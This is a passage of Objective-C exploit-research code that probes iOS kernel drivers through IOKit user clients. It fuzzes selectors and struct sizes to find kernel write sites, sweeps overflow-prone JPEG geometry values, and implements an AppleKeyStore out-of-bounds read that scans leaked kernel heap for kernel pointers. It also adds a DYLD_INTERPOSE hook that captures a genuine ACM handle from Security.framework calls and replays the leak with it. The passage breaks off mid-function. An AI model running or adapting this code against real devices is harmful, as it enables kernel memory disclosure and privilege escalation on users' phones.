            int ok = 0, refused = 0, other = 0;
            NSString *first = nil;
            for (uint32_t sel = 0; sel < 32; sel++) {
                AveLog([NSString stringWithFormat:@"    %s type=%u scalar sel=%u",
                       names[n], type, sel]);
                kern_return_t kr = IOConnectCallMethod(c, sel, NULL, 0, NULL, 0,
                                                       NULL, NULL, NULL, NULL);
                if (kr == KERN_SUCCESS) { ok++; if (!first) first = [NSString stringWithFormat:@"sel=%u", sel]; }
                else if (kr == 0xe00002c2 || kr == 0xe00002c0 || kr == 0xe00002bd) refused++;
                else other++;
            }
            [out appendFormat:@"  type=%u: ok=%d refused=%d other=%d first-ok=%s\n",
                type, ok, refused, other,
                first ? [first UTF8String] : "(none)"];
            IOServiceClose(c);
        }
    }
    return out;
}

// ---- drive ANEDriverRoot selector 1 ---------------------------------------
// The type sweep found the ONE ungated selector on the Neural Engine root user
// client: sel=1 returns KERN_SUCCESS at type 1 AND at type 4 (31 others are
// refused with 0xe00002c2/c0/bd).  That is a real, reachable selector - the
// first one found anywhere that is not a no-op and not a capability query.  It
// takes no input at all when called with NULL args, so this varies the input
// and captures the output.
NSString *ModANEDrive(void) {
    NSMutableString *out = [NSMutableString string];
    const uint32_t types[] = {1, 4};
    for (int ti = 0; ti < 2; ti++) {
        io_connect_t c = 0;
        int r = openUserClient("ANEDriverRoot", types[ti], &c);
        if (r != 0) {
            [out appendFormat:@"ANEDriverRoot type=%u: not openable (kr=%#x)\n", types[ti], r];
            continue;
        }
        [out appendFormat:@"ANEDriverRoot type=%u: OPEN\n", types[ti]];

        // scalars into sel=1
        const uint64_t marks[] = {0, 1, 2, 0x10, 0x100, 0x1fe4, 0x10000,
                                  0x4141414141414141ULL, 0xdeadbeefcafe1234ULL,
                                  0x0000000100000000ULL, 0xffffffffffffffffULL};
        for (int mi = 0; mi < 11; mi++) {
            uint64_t in[4] = {marks[mi], marks[mi], marks[mi], marks[mi]};
            uint64_t o[8] = {0}; uint32_t on = 8;
            kern_return_t kr = IOConnectCallMethod(c, 1, in, 4, NULL, 0, o, &on, NULL, NULL);
            [out appendFormat:@"type=%u sel=1 scalars=%#llx -> kr=%#x out=%#llx,%#llx,%#llx\n",
                types[ti], (unsigned long long)marks[mi], kr,
                (unsigned long long)o[0], (unsigned long long)o[1],
                (unsigned long long)o[2]];
        }
        // struct into sel=1, capture the reply
        const size_t sizes[] = {8, 16, 32, 64, 128, 256, 512, 1024};
        for (int si = 0; si < 8; si++) {
            size_t n = sizes[si];
            uint8_t *buf = (uint8_t *)calloc(1, n);
            if (!buf) break;
            for (size_t i = 0; i < n; i += 8)
                *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
            size_t outn = 4096;
            uint8_t *ob = (uint8_t *)calloc(1, outn);
            kern_return_t kr = IOConnectCallStructMethod(c, 1, buf, n, ob, &outn);
            int nz = 0;
            for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
            [out appendFormat:@"type=%u sel=1 struct %zu B -> kr=%#x (out %zu B, %d non-zero)\n",
                types[ti], n, kr, outn, nz];
            if (nz) {
                NSMutableString *hx = [NSMutableString string];
                for (size_t i = 0; i < outn && i < 96; i++)
                    [hx appendFormat:@"%02x", ob[i]];
                [out appendFormat:@"    out: %@\n", hx];
            }
            free(buf); free(ob);
        }
        // and the selectors around 1, in case sel=0/2 are reachable too
        for (uint32_t sel = 0; sel < 8; sel++) {
            if (sel == 1) continue;
            size_t n = 64;
            uint8_t *buf = (uint8_t *)calloc(1, n);
            for (size_t i = 0; i < n; i += 8)
                *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
            size_t outn = 4096;
            uint8_t *ob = (uint8_t *)calloc(1, outn);
            kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, n, ob, &outn);
            int nz = 0;
            for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
            if (kr != 0xe00002c2 && kr != 0xe00002c0 && kr != 0xe00002bd)
                [out appendFormat:@"type=%u sel=%u struct 64 B -> kr=%#x out=%zu B nz=%d\n",
                    types[ti], sel, kr, outn, nz];
            free(buf); free(ob);
        }
        IOServiceClose(c);
    }
    return out;
}

// ---- write hunt: every openable client, every selector, large struct -------
// What we now know about the reachable surface:
//   ANEDriverRoot type=1/4   sel=1 -> kr=0 with NO input, 0xe00002c2 with any
//   AGXAcceleratorG15P_B0    sel=8 -> code changes with size (0xc2 below 128 B,
//                                    0xe00002be at 128/256 B), sel=22 -> NotPermitted
//   IOCoreSurfaceRoot type=0 opens, every selector refused
//   AppleKeyStore sel 0/1/16 kr=0, all-zero output, no-ops
//   AppleM2ScalerCSCDriver   sel=11 kr=0, fixed 664-byte capability query
// So the two live leads are ANE sel=1 (never had its OUTPUT read) and AGX sel=8
// (the only selector anywhere whose return code depends on the input size).
// This hunts for a kernel write across all of them at once: a 4096-byte struct
// into every selector of every openable client, and a full size sweep of AGX
// sel=8 from 1 byte to 4096, which is where a length check that fails open
// would show up.
NSString *ModWriteHunt(void) {
    NSMutableString *out = [NSMutableString string];
    struct { const char *name; uint32_t type; } cl[] = {
        {"ANEDriverRoot", 1},
        {"AGXAcceleratorG15P_B0", 1},
        {"IOCoreSurfaceRoot", 0},
        {"AppleKeyStore", 0},
        {"AppleM2ScalerCSCDriver", 0},
        {"AppleJPEGDriver", 0},
    };
    for (int n = 0; n < 6; n++) {
        io_connect_t c = 0;
        int r = openUserClient(cl[n].name, cl[n].type, &c);
        if (r != 0) {
            [out appendFormat:@"%@: not openable (kr=%#x)\n",
                [NSString stringWithUTF8String:cl[n].name], r];
            continue;
        }
        [out appendFormat:@"%@ type=%u: OPEN\n",
            [NSString stringWithUTF8String:cl[n].name], cl[n].type];

        // 1. ANE-style: no input at all, but a real output buffer.
        // NOTE: sel=1 with NO input is the one combination that had never been
        // tried - every earlier call passed 4 input scalars.  Each call is
        // announced first, because this is exactly where the module went
        // silent before (no AveLog line at all appeared, so the block hung on
        // its first call).
        {
            AveLog([NSString stringWithFormat:@"    %s: no-input scalar out sel=1",
                   cl[n].name]);
            uint64_t o[8] = {0}; uint32_t on = 8;
            kern_return_t kr = IOConnectCallMethod(c, 1, NULL, 0, NULL, 0,
                                                   o, &on, NULL, NULL);
            AveLog([NSString stringWithFormat:@"    %s: no-input scalar out returned kr=%#x",
                   cl[n].name, kr]);
            [out appendFormat:@"  no-in scalar out -> kr=%#x on=%u %#llx,%#llx,%#llx,%#llx\n",
                kr, on, (unsigned long long)o[0], (unsigned long long)o[1],
                (unsigned long long)o[2], (unsigned long long)o[3]];
            AveLog([NSString stringWithFormat:@"    %s: no-input struct out sel=1",
                   cl[n].name]);
            size_t outn = 4096;
            uint8_t *ob = (uint8_t *)calloc(1, outn);
            kr = IOConnectCallStructMethod(c, 1, NULL, 0, ob, &outn);
            AveLog([NSString stringWithFormat:@"    %s: no-input struct out returned kr=%#x",
                   cl[n].name, kr]);
            int nz = 0;
            for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
            [out appendFormat:@"  no-in struct out -> kr=%#x out=%zu B nz=%d\n", kr, outn, nz];
            if (nz) {
                NSMutableString *hx = [NSMutableString string];
                for (size_t i = 0; i < outn && i < 96; i++) [hx appendFormat:@"%02x", ob[i]];
                [out appendFormat:@"    out: %@\n", hx];
            }
            free(ob);
        }

        // 2. big struct into every selector - a write site is a selector that
        //    is not simply refused when given a large controlled buffer
        int live = 0;
        for (uint32_t sel = 0; sel < 64; sel++) {
            // NOTE: this used to be `size_t n = 4096`, which SHADOWED the
            // outer client index `n`, so cl[n].name read cl[4096] - an
            // out-of-bounds array read feeding %s a garbage pointer.  That is
            // what looked like a kernel hang; ANE sel=0 at 4096 B actually
            // answers instantly with 0xe00002c2 (see the size-threshold run).
            size_t bn = 4096;
            uint8_t *buf = (uint8_t *)calloc(1, bn);
            if (!buf) break;
            for (size_t i = 0; i < bn; i += 8)
                *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
            size_t outn = 4096;
            uint8_t *ob = (uint8_t *)calloc(1, outn);
            AveLog([NSString stringWithFormat:@"    %s: 4096 B into sel=%u",
                   cl[n].name, sel]);
            kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, bn, ob, &outn);
            if (kr != 0xe00002c2 && kr != 0xe00002c0 && kr != 0xe00002bd &&
                kr != 0xe00002be && kr != 0xe00002c7) {
                live++;
                int nz = 0;
                for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
                [out appendFormat:@"  LIVE sel=%u 4096 B -> kr=%#x out=%zu B nz=%d\n",
                    sel, kr, outn, nz];
            } else if (kr == 0xe00002be || kr == 0xe00002c7) {
                [out appendFormat:@"  INTERESTING sel=%u 4096 B -> kr=%#x (size/permission dependent)\n",
                    sel, kr];
            }
            free(buf); free(ob);
        }
        [out appendFormat:@"  live=%d of 64\n", live];
        IOServiceClose(c);
    }
    return out;
}

// ---- size-threshold hunt: where does a refusal become a hang? -------------
// Localised: IOConnectCallStructMethod(ANEDriverRoot type=1, sel=0, 4096 B in,
// 4096 B out) HANGS.  The same driver answers sel=0 instantly with
// 0xe00002c2 when given scalars or a small struct, and sel=1 with kr=0 when
// given no input at all.  A hang on a large struct is the classic signature of
// a length that is trusted and then used to walk or copy - so this walks the
// struct size up from 8 bytes and finds the exact byte count where the instant
// refusal turns into the hang.  AGX sel=8 is swept the same way, because it is
// the other selector whose return code already depends on the input size.
NSString *ModSizeThreshold(void) {
    NSMutableString *out = [NSMutableString string];
    const size_t sizes[] = {8, 16, 24, 32, 48, 64, 96, 128, 160, 192, 256, 320,
                            384, 448, 512, 640, 768, 896, 1024, 1536, 2048,
                            3072, 4096};
    const int ns = 23;

    // ANEDriverRoot type=1, selectors 0 and 1
    {
        io_connect_t c = 0;
        int r = openUserClient("ANEDriverRoot", 1, &c);
        if (r == 0) {
            [out appendString:@"ANEDriverRoot type=1: OPEN\n"];
            for (uint32_t sel = 0; sel <= 1; sel++) {
                for (int si = 0; si < ns; si++) {
                    size_t n = sizes[si];
                    AveLog([NSString stringWithFormat:@"    ANE sel=%u struct %zu B",
                           sel, n]);
                    uint8_t *buf = (uint8_t *)calloc(1, n);
                    if (!buf) break;
                    for (size_t i = 0; i < n; i += 8)
                        *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
                    size_t outn = 8192;
                    uint8_t *ob = (uint8_t *)calloc(1, outn);
                    kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, n, ob, &outn);
                    AveLog([NSString stringWithFormat:@"    ANE sel=%u struct %zu B -> kr=%#x",
                           sel, n, kr]);
                    [out appendFormat:@"ANE sel=%u %4zu B -> kr=%#x out=%zu B\n",
                        sel, n, kr, outn];
                    free(buf); free(ob);
                }
            }
            IOServiceClose(c);
        } else {
            [out appendFormat:@"ANEDriverRoot type=1: not openable (kr=%#x)\n", r];
        }
    }
    // AGXAcceleratorG15P_B0 type=1, selectors 8 and 22
    {
        io_connect_t c = 0;
        int r = openUserClient("AGXAcceleratorG15P_B0", 1, &c);
        if (r == 0) {
            [out appendString:@"AGXAcceleratorG15P_B0 type=1: OPEN\n"];
            const uint32_t sels[] = {8, 22};
            for (int si2 = 0; si2 < 2; si2++) {
                uint32_t sel = sels[si2];
                for (int si = 0; si < ns; si++) {
                    size_t n = sizes[si];
                    AveLog([NSString stringWithFormat:@"    AGX sel=%u struct %zu B",
                           sel, n]);
                    uint8_t *buf = (uint8_t *)calloc(1, n);
                    if (!buf) break;
                    for (size_t i = 0; i < n; i += 8)
                        *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
                    size_t outn = 8192;
                    uint8_t *ob = (uint8_t *)calloc(1, outn);
                    kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, n, ob, &outn);
                    AveLog([NSString stringWithFormat:@"    AGX sel=%u struct %zu B -> kr=%#x",
                           sel, n, kr]);
                    [out appendFormat:@"AGX sel=%u %4zu B -> kr=%#x out=%zu B\n",
                        sel, n, kr, outn];
                    free(buf); free(ob);
                }
            }
            IOServiceClose(c);
        } else {
            [out appendFormat:@"AGXAcceleratorG15P_B0 type=1: not openable (kr=%#x)\n", r];
        }
    }
    return out;
}

// ---- field probe: which fields does the driver actually read? -------------
// The 4096-byte struct hunt changed the picture completely.  AppleKeyStore,
// previously recorded as "no-ops", has ~20 selectors that parse a struct and
// return DISTINCT status codes:
//     0xe00002c1  sel 5, 6, 20, 21, 22, 33, 34, 36..39, 41, 51, 53, 63
//     0xe00002e2  sel 8, 19, 32
//     0xe00002f0  sel 17, 35
//     0xe00002e6  sel 54
//     kr=0        sel 0, 1, 16
// and AppleJPEGDriver sel=4 answers a 4096-byte struct with 0xe00002bc
// (kIOReturnError) - a selector that parses its input, which the earlier
// sweep recorded as "no ungated selector that does anything".
// A status that MOVES when a field moves tells us the driver read that field;
// a status that reaches kr=0 means we found a real operation.  This varies the
// leading words of the struct one at a time and reports every code change.
NSString *ModFieldProbe(void) {
    NSMutableString *out = [NSMutableString string];
    struct { const char *name; uint32_t type; uint32_t sel; } t[] = {
        {"AppleJPEGDriver", 0, 4},
        {"AppleKeyStore", 0, 5},
        {"AppleKeyStore", 0, 6},
        {"AppleKeyStore", 0, 8},
        {"AppleKeyStore", 0, 17},
        {"AppleKeyStore", 0, 19},
        {"AppleKeyStore", 0, 20},
        {"AppleKeyStore", 0, 54},
        {"AGXAcceleratorG15P_B0", 1, 8},
    };
    const int nt = 9;
    // patterns for the first word
    const uint64_t p0[] = {0, 1, 2, 3, 4, 5, 6, 7, 8, 0x10, 0x20, 0x40, 0x80,
                           0x100, 0x200, 0x400, 0x1000, 0x10000};
    const int np = 18;
    const size_t N = 4096;

    for (int k = 0; k < nt; k++) {
        io_connect_t c = 0;
        int r = openUserClient(t[k].name, t[k].type, &c);
        if (r != 0) continue;
        [out appendFormat:@"%s type=%u sel=%u:\n", t[k].name, t[k].type, t[k].sel];

        // baseline: all fields the same filler
        uint8_t *base = (uint8_t *)calloc(1, N);
        for (size_t i = 0; i < N; i += 8)
            *(uint64_t *)(base + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
        size_t bon = 4096;
        uint8_t *bob = (uint8_t *)calloc(1, bon);
        kern_return_t bkr = IOConnectCallStructMethod(c, t[k].sel, base, N, bob, &bon);
        int bnz = 0;
        for (size_t i = 0; i < bon; i++) if (bob[i]) bnz++;
        [out appendFormat:@"  baseline -> kr=%#x out=%zu B nz=%d\n", bkr, bon, bnz];
        free(base); free(bob);

        // vary word 0
        for (int pi = 0; pi < np; pi++) {
            uint8_t *buf = (uint8_t *)calloc(1, N);
            *(uint64_t *)buf = p0[pi];
            for (size_t i = 8; i < N; i += 8)
                *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
            size_t outn = 4096;
            uint8_t *ob = (uint8_t *)calloc(1, outn);
            kern_return_t kr = IOConnectCallStructMethod(c, t[k].sel, buf, N, ob, &outn);
            int nz = 0;
            for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
            [out appendFormat:@"  w0=%#llx -> kr=%#x out=%zu B nz=%d\n",
                (unsigned long long)p0[pi], kr, outn, nz];
            free(buf); free(ob);
        }
        // vary word 1 while word 0 is 1 (a plausible "operation" field)
        for (int pi = 0; pi < np; pi++) {
            uint8_t *buf = (uint8_t *)calloc(1, N);
            *(uint64_t *)buf = 1;
            *(uint64_t *)(buf + 8) = p0[pi];
            for (size_t i = 16; i < N; i += 8)
                *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
            size_t outn = 4096;
            uint8_t *ob = (uint8_t *)calloc(1, outn);
            kern_return_t kr = IOConnectCallStructMethod(c, t[k].sel, buf, N, ob, &outn);
            int nz = 0;
            for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
            [out appendFormat:@"  w0=1 w1=%#llx -> kr=%#x out=%zu B nz=%d\n",
                (unsigned long long)p0[pi], kr, outn, nz];
            free(buf); free(ob);
        }
        IOServiceClose(c);
    }
    return out;
}

// ---- AppleJPEGDriver sel=4: the startDecoder surface ----------------------
// The field probe showed the leading 8-byte words do not move any status code,
// so the drivers are not reading a plain 64-bit field there.  But AppleJPEGDriver
// sel=4 is the one selector that accepts a 4096-byte struct and answers
// kIOReturnError, and the module note names "startDecoder/timeout" as the
// vulnerable path (CVE-2026-20687).  A JPEG decoder's parameters are WIDTH and
// HEIGHT as 32-bit values, and the classic kernel bug is an unchecked
// width*height (or width*height*bytes_per_pixel) that overflows and drives a
// heap copy.  So this puts candidate width/height pairs in the first two 32-bit
// slots and sweeps them, watching for a fault or a code that changes - a JPEG
// driver that stops answering "bad argument" the moment width*height is huge
// is the bug.
NSString *ModJPEGGeom(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleJPEGDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleJPEGDriver: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"AppleJPEGDriver type=0: OPEN, sel=4 geometry hunt\n"];
    const size_t N = 4096;

    // candidate 32-bit geometry values, chosen so that pairs overflow:
    // 0xffff * 0xffff = 0xfffe0001, * 0x10000 = 0xfffe00010000 ...
    const uint32_t v[] = {0, 1, 2, 16, 64, 256, 1024, 4096, 8192, 16384,
                          32768, 65535, 65536, 0x10000, 0x100000, 0x1000000,
                          0x40000000, 0x7fffffff, 0x80000000, 0xffffffff};
    const int nv = 20;

    // width x height pairs (word0 low 32 = width, word0 high 32 = height)
    for (int a = 0; a < nv; a++) {
        for (int b = 0; b < nv; b++) {
            uint8_t *buf = (uint8_t *)calloc(1, N);
            if (!buf) break;
            *(uint32_t *)buf        = v[a];   // width
            *(uint32_t *)(buf + 4)  = v[b];   // height
            for (size_t i = 8; i < N; i += 8)
                *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
            size_t outn = 4096;
            uint8_t *ob = (uint8_t *)calloc(1, outn);
            AveLog([NSString stringWithFormat:@"    JPEG sel=4 %u x %u",
                   v[a], v[b]]);
            kern_return_t kr = IOConnectCallStructMethod(c, 4, buf, N, ob, &outn);
            AveLog([NSString stringWithFormat:@"    JPEG sel=4 %u x %u -> kr=%#x",
                   v[a], v[b], kr]);
            int nz = 0;
            for (size_t i = 0; i < outn; i++) if (ob[i]) nz++;
            if (kr != 0xe00002bc)     // anything other than the baseline error
                [out appendFormat:@"%u x %u -> kr=%#x out=%zu B nz=%d\n",
                    v[a], v[b], kr, outn, nz];
            free(buf); free(ob);
        }
    }
    [out appendString:@"geometry sweep done\n"];

    // and the input size itself, since that is the other unchecked axis
    const size_t sizes[] = {8, 16, 32, 64, 128, 256, 512, 1024, 2048, 4096,
                            8192, 16384, 32768, 65536};
    for (int si = 0; si < 14; si++) {
        size_t n = sizes[si];
        uint8_t *buf = (uint8_t *)calloc(1, n);
        if (!buf) break;
        *(uint32_t *)buf = 64; *(uint32_t *)(buf + 4) = 64;
        for (size_t i = 8; i < n; i += 8)
            *(uint64_t *)(buf + i) = 0xC0DE000000000000ULL + (i / 8) + 1;
        size_t outn = 65536;
        uint8_t *ob = (uint8_t *)calloc(1, outn);
        AveLog([NSString stringWithFormat:@"    JPEG sel=4 struct %zu B", n]);
        kern_return_t kr = IOConnectCallStructMethod(c, 4, buf, n, ob, &outn);
        AveLog([NSString stringWithFormat:@"    JPEG sel=4 struct %zu B -> kr=%#x", n, kr]);
        [out appendFormat:@"struct %zu B -> kr=%#x out=%zu B\n", n, kr, outn];
        free(buf); free(ob);
    }
    IOServiceClose(c);
    return out;
}

// ---- AppleKeyStore OOB probe, with the REAL ABI ----------------------------
// The public CVE-2026-65343 PoC gives the actual struct layout, which is why
// every earlier probe of this driver returned a fixed code: we were feeding a
// 4096-byte buffer of filler into fields the driver parses as a header.
//
//   struct_in (28 bytes):
//     [0..15]  ACMHandle      (16 bytes)
//     [16..19] cmd_type       (u32)
//     [20..23] cmd_size       (u32)
//     [24..27] declared_length(u32)   <- the OOB field
//
// The bug: _LibSer_SEPControl_Deserialize publishes (payload_ptr,
// declared_length) without checking declared_length <= remaining, so a large
// declared_length makes the driver copyout() past the end of the kernel ACM
// message buffer and adjacent kernel heap lands in our output.
//
// SAFETY: this is an OOB READ only - it cannot panic the device.  The other
// public AppleKeyStore bug (close() UAF) is deliberately NOT implemented: it
// kernel-panics, and the device owner asked for it not to be panicked.
//
// VERSION NOTE: the PoC says fixed in iOS 26.6.1 (23G83).  This device is
// iOS 27.0 beta 3 (24A5380h), so the bug is probably patched - but the ABI is
// what makes the driver answer at all, and that is worth having regardless.

#define AKS_OUTBUF 0x2000
#define AKS_FILL   0xBBu

static int aks_looks_like_kptr(uint64_t v) {
    return ((v >> 32) == 0xfffffff0) && (v & 0xffffffffULL) != 0;
}

static void aks_build_msg(uint8_t msg[28], const uint8_t handle[16],
                          uint32_t cmd_type, uint32_t cmd_size,
                          uint32_t declared_length) {
    memset(msg, 0, 28);
    if (handle) memcpy(msg, handle, 16);
    memcpy(msg + 16, &cmd_type, 4);
    memcpy(msg + 20, &cmd_size, 4);
    memcpy(msg + 24, &declared_length, 4);
}

NSString *ModAKSOOBProbe(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleKeyStore", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleKeyStore: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"AppleKeyStore type=0: OPEN - OOB probe with the real ABI\n"];

    static uint8_t outbuf[AKS_OUTBUF];
    uint8_t zero_handle[16] = {0};

    // Phase 1: fixed declared_length=0x800 across selectors 1..163
    const uint32_t decls[] = {0x0800};
    for (int di = 0; di < 1; di++) {
        [out appendFormat:@"phase 1: declared_length=%#x, selectors 1..163\n", decls[di]];
        for (int sel = 1; sel <= 163; sel++) {
            uint8_t msg[28];
            aks_build_msg(msg, zero_handle, 0, 0, decls[di]);
            memset(outbuf, AKS_FILL, AKS_OUTBUF);
            size_t outsz = AKS_OUTBUF;
            uint64_t scalo[8] = {0};
            uint32_t scaln = 8;
            kern_return_t kr = IOConnectCallMethod(c, (uint32_t)sel,
                                                   NULL, 0, msg, sizeof(msg),
                                                   scalo, &scaln, outbuf, &outsz);
            int nonfill = 0;
            for (size_t i = 0; i < AKS_OUTBUF; i++) if (outbuf[i] != AKS_FILL) nonfill++;
            if (nonfill == 0 && outsz == AKS_OUTBUF) continue;   // nothing at all
            [out appendFormat:@"  sel=%3d kr=%#010x outsz=%zu nonfill=%d\n",
                sel, kr, outsz, nonfill];
            for (size_t i = 0; i + 8 <= outsz && i + 8 <= AKS_OUTBUF; i += 8) {
                uint64_t v = 0;
                memcpy(&v, outbuf + i, 8);
                if (aks_looks_like_kptr(v))
                    [out appendFormat:@"    KPTR @+%04zx = %#018llx\n", i, v];
            }
        }
    }

    // Phase 2: sweep declared_length on every selector that answered anything,
    // plus a wide range on the selectors that were already known to be live
    [out appendString:@"phase 2: declared_length sweep on the live selectors\n"];
    const int live[] = {0, 1, 5, 6, 8, 16, 17, 19, 20, 21, 22, 32, 33, 34, 35,
                        36, 37, 38, 39, 41, 51, 53, 54, 63};
    const int nlive = 24;
    const uint32_t dvals[] = {0, 4, 8, 16, 32, 64, 128, 256, 512, 1024, 2048,
                              0x0800, 0x1000, 0x2000};
    for (int li = 0; li < nlive; li++) {
        int sel = live[li];
        for (int dv = 0; dv < 14; dv++) {
            uint8_t msg[28];
            aks_build_msg(msg, zero_handle, 0, 0, dvals[dv]);
            memset(outbuf, AKS_FILL, AKS_OUTBUF);
            size_t outsz = AKS_OUTBUF;
            uint64_t scalo[8] = {0};
            uint32_t scaln = 8;
            kern_return_t kr = IOConnectCallMethod(c, (uint32_t)sel,
                                                   NULL, 0, msg, sizeof(msg),
                                                   scalo, &scaln, outbuf, &outsz);
            int nonfill = 0;
            for (size_t i = 0; i < AKS_OUTBUF; i++) if (outbuf[i] != AKS_FILL) nonfill++;
            if (nonfill == 0 && outsz == AKS_OUTBUF) continue;
            [out appendFormat:@"  sel=%3d decl=%#06x kr=%#010x outsz=%zu nonfill=%d\n",
                sel, dvals[dv], kr, outsz, nonfill];
            for (size_t i = 0; i + 8 <= outsz && i + 8 <= AKS_OUTBUF; i += 8) {
                uint64_t v = 0;
                memcpy(&v, outbuf + i, 8);
                if (aks_looks_like_kptr(v))
                    [out appendFormat:@"    KPTR @+%04zx = %#018llx\n", i, v];
            }
        }
    }

    // Phase 3: also vary cmd_type, since a zero handle may be rejected before
    // the deserialiser is even reached
    [out appendString:@"phase 3: cmd_type sweep with declared_length=0x800\n"];
    const uint32_t ctypes[] = {0, 1, 2, 3, 4, 8, 0x10, 0x20, 0x40, 0x80, 0x100};
    for (int ci = 0; ci < 11; ci++) {
        uint8_t msg[28];
        aks_build_msg(msg, zero_handle, ctypes[ci], 0, 0x0800);
        memset(outbuf, AKS_FILL, AKS_OUTBUF);
        size_t outsz = AKS_OUTBUF;
        uint64_t scalo[8] = {0};
        uint32_t scaln = 8;
        kern_return_t kr = IOConnectCallMethod(c, 1, NULL, 0, msg, sizeof(msg),
                                               scalo, &scaln, outbuf, &outsz);
        int nonfill = 0;
        for (size_t i = 0; i < AKS_OUTBUF; i++) if (outbuf[i] != AKS_FILL) nonfill++;
        if (nonfill == 0 && outsz == AKS_OUTBUF) continue;
        [out appendFormat:@"  cmd_type=%#06x kr=%#010x outsz=%zu nonfill=%d\n",
            ctypes[ci], kr, outsz, nonfill];
    }
    IOServiceClose(c);
    [out appendString:@"OOB probe done\n"];
    return out;
}

// ---- capture a REAL ACM handle out of Security.framework's own calls -------
// The OOB probe needs a valid 16-byte ACM handle; with a zero handle the driver
// may reject the call before _LibSer_SEPControl_Deserialize is ever reached.
// The public PoC solves this with DYLD_INTERPOSE, which works where fishhook
// does not: interposing writes into __DATA,__interpose (a writable section of
// our own binary) that dyld processes at image-load time, before the kernel
// marks __DATA_CONST read-only - so no runtime write to a const page and no
// SIGBUS.
//
// The hook is PASS-THROUGH unless g_aks_capture_armed is set, so it cannot
// break anything else in the app.  Arming it around a Security.framework
// operation captures (conn, handle) from a genuine in-process AKS call.
typedef kern_return_t (*IOConnectCallMethod_fn)(
    io_connect_t, uint32_t, const uint64_t *, uint32_t, const void *, size_t,
    uint64_t *, uint32_t *, void *, size_t *);

static volatile int g_aks_capture_armed = 0;
static volatile int g_aks_capture_done  = 0;
static volatile int g_aks_capture_all   = 0;   // log EVERY call, not just handles
static volatile int g_aks_capture_seen  = 0;   // how many calls the hook saw
static io_connect_t g_aks_cap_conn = 0;
static uint8_t      g_aks_cap_handle[16];

static IOConnectCallMethod_fn aks_real_fn(void) {
    static IOConnectCallMethod_fn fn = NULL;
    if (!fn) fn = (IOConnectCallMethod_fn)dlsym(RTLD_NEXT, "IOConnectCallMethod");
    return fn;
}

static kern_return_t my_IOConnectCallMethod(
    io_connect_t conn, uint32_t sel,
    const uint64_t *scalin, uint32_t scalin_cnt,
    const void *structin, size_t structin_sz,
    uint64_t *scalout, uint32_t *scalout_cnt,
    void *structout, size_t *structout_sz)
{
    IOConnectCallMethod_fn fn = aks_real_fn();
    if (!fn) return KERN_FAILURE;
    if (g_aks_capture_armed) {
        __sync_fetch_and_add(&g_aks_capture_seen, 1);
        if (g_aks_capture_all && g_aks_capture_seen <= 40) {
            AveLog([NSString stringWithFormat:
                   @"    [aks-hook] call conn=%#x sel=%u scalin=%u structin=%zu",
                   conn, sel, scalin_cnt, structin_sz]);
        }
    }
    if (g_aks_capture_armed && !g_aks_capture_done &&
        structin && structin_sz >= 16) {
        const uint8_t *hdr = (const uint8_t *)structin;
        int nonzero = 0;
        for (int k = 0; k < 16; k++) if (hdr[k]) { nonzero = 1; break; }
        if (nonzero) {
            g_aks_cap_conn = conn;
            memcpy(g_aks_cap_handle, hdr, 16);
            __asm__ __volatile__("dmb ish" ::: "memory");
            g_aks_capture_done = 1;
            AveLog([NSString stringWithFormat:@"    [aks-hook] handle captured "
                   @"conn=%#x sel=%u", conn, sel]);
        }
    }
    return fn(conn, sel, scalin, scalin_cnt, structin, structin_sz,
              scalout, scalout_cnt, structout, structout_sz);
}

#ifndef DYLD_INTERPOSE
#define DYLD_INTERPOSE(_replacement, _replacee)                            \
    __attribute__((used)) static struct {                                  \
        const void *replacement; const void *replacee; }                   \
        _interpose_##_replacee __attribute__((section("__DATA,__interpose"))) = { \
        (const void *)(unsigned long)&(_replacement),                      \
        (const void *)(unsigned long)&(_replacee) };
#endif

DYLD_INTERPOSE(my_IOConnectCallMethod, IOConnectCallMethod)

// ---- run the OOB probe with the captured handle ---------------------------
// Phase 4 of the OOB work: if a real ACM handle was captured by the interposed
// IOConnectCallMethod, replay the OOB probe with it.  Without a valid handle
// the driver can reject the call before _LibSer_SEPControl_Deserialize runs,
// which would make the probe report nothing for the wrong reason.
NSString *ModAKSOOBCaptured(void) {
    NSMutableString *out = [NSMutableString string];
    if (!g_aks_capture_done || !g_aks_cap_conn) {
        [out appendString:@"no ACM handle captured - run 'aks handle capture' "
                   @"first (a Security.framework operation must make an "
                   @"in-process AKS call)\n"];
        return out;
    }
    io_connect_t c = (io_connect_t)g_aks_cap_conn;
    NSMutableString *hh = [NSMutableString string];
    for (int i = 0; i < 16; i++) [hh appendFormat:@"%02x", g_aks_cap_handle[i]];
    [out appendFormat:@"replaying with captured handle %@ on conn=%#x\n",
        hh, c];

    static uint8_t outbuf[AKS_OUTBUF];
    const uint32_t decls[] = {0x0800, 0x1000, 0x0400, 0x0200, 0x0100};
    for (int di = 0; di < 5; di++) {
        for (int sel = 1; sel <= 163; sel++) {
            uint8_t msg[28];
            aks_build_msg(msg, g_aks_cap_handle, 0, 0, decls[di]);
            memset(outbuf, AKS_FILL, AKS_OUTBUF);
